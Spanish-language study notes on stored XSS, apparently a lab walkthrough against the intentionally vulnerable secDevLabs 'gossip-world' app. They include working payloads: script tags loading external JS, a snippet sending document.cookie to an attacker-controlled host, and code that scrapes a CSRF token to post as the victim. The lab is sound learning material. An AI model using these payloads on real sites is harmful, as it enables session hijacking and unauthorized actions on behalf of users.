---
tags:
  - "#xxs"
  - "#js"
  - "#owasp"
---
> un XXS es la inyección de código js en la pagina y que este código en la pagina se ejecute y nos pueda llegar a proporcionar información que puede ser relevante ante ante nosotros a partir de un secuestro de cookies o incluso realizar acciones si la pagina no llega a estar 100% segura como pude ser que si se hace una petición post con ciertos  datos pueda realizar acciones que un 3 usuario no tenga conocimiento 

# Reconocimiento 

> lo ideal es que tu puedas ver el contenido que acabas de mostrar, osea puede llegar a ser un post o un chat algo por el estilo que se vea en tu pantall una vez envido a el servidor 

> INYECTAR HTML 

> para saber si realmente hay un XXS debemos de ver si podemos meter alguna etiquete de HTML como un H1 ya que el XXS pasa con etiquetas de js de HTML 

# laboratorio 

> las pruebas las vamos a hacer del siguiente repositorio 

[https://github.com/globocom/secDevLabs](https://github.com/globocom/secDevLabs)


 > lo vas a clonar  y te vas a meter a la siguiente ruta  `secDevLabs/owasp-top10-2021-apps/a3/gossip-world ` y vas a ejecutar `make install` y esperas a que se inicie todo 

> vas a crear 2 cuentas para ver el potencial que tiene este tipo de ataques 

![[Pasted image 20240125064020.png]]

> en mi caso voy a tener 2 navegadores para simular 2 usuarios simultáneos 

> cuando nos logeamos vemos que podemos hacer un post que van a ver todas las persona que estén conectadas y eso supone un riesgo 

> si creamos un post normal y le metemos un  H1 para probar si podemos meter HTML 

![[Pasted image 20240125064315.png]]

> y como resultado del post podemos ver que si se ve un poco diferente esto quiere decir que si pudimos meter código HTML

![[Pasted image 20240125064741.png]]

> ahora para lograr mete código js hay dos maneras de hacerlo una que seria crear una etiqueta js y me te todo el código que queremos que haga como puede ser mandar la cookie de session y podernos autenticar o hacer que la etiqueta busque el código js en un servidor externo 

``` html 
<!-- esto es para un external js --> 
<script src="http://192.168.1.15/pwnt.js"></script>

<!-- este es una para que sea una accion ya definida -->

<script> 
alert('hola esto es una alerta de xxs')
</script> 
```

> si en el post que hagas metes alguno de estos códigos cuando la pagina se recargue va a ejecutar esto haciendo que se puede efectuar el xxs

> veremos un external js con el secuestro de la cookie 

``` js 
var request = new XMLHttpRequest();
request.open('GET','http://192.168.1.15?cookie=' + document.cookie)
request.send(); 
```

> y en el post le voy a dar la ruta para que pueda verlo con python3, cuando el usuario 2 vea el post vamos a ver que pasa en el servidor de python3 

``` html
<script src="http://192.168.1.15/pwnt.js"></script>
```

> servidor python3 

![[Pasted image 20240125071401.png]]

> ya nos podemos logrear con esta cookie recuerda que para saber si se puede sacar la cookie el HttpOnly debe de estar desactivado y si no podemos ver la cookie pues podemos hacer varias cosas como lo puede ser el que esa persona mande la solicitud por nosotros ósea que digamos que necesitamos que x persona mande un post pero no lo quiere hacer entonces nosotros hacemos que por js mande una petición de post y que se mande como la persona loggeada


> vemos que la peticon sale asi para el crear un post por que lo podemos ver con [[BurpSuite]] 


> aca lo que hace es mandar una peticion a `newgossip` para poder sacar el _csrf_token para poder mandar el post con el token del servidor  

```js 
var d = "http://192.168.1.15:10007/newgossip";
var r1 = new XMLHttpRequest();
r1.open('GET', d , false); 
r1.withCredentials = true; 
r1.send();

var response =  r1.responseText;
var parser = new DOMParser();
var doc = parser.parseFromString(response,'text/html');
var token = doc.getElementsByName("_csrf_token")[0].value;

console.log(token)

var r2 = new XMLHttpRequest();
var data = "title=hola&subtitle=perra&text=hola+_csrf_token=" + token;
r2.open('POST',"http://192.168.1.15:10007/newgossip", false);
r2.withCredentials = true;
r2.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
r2.send(data);

```
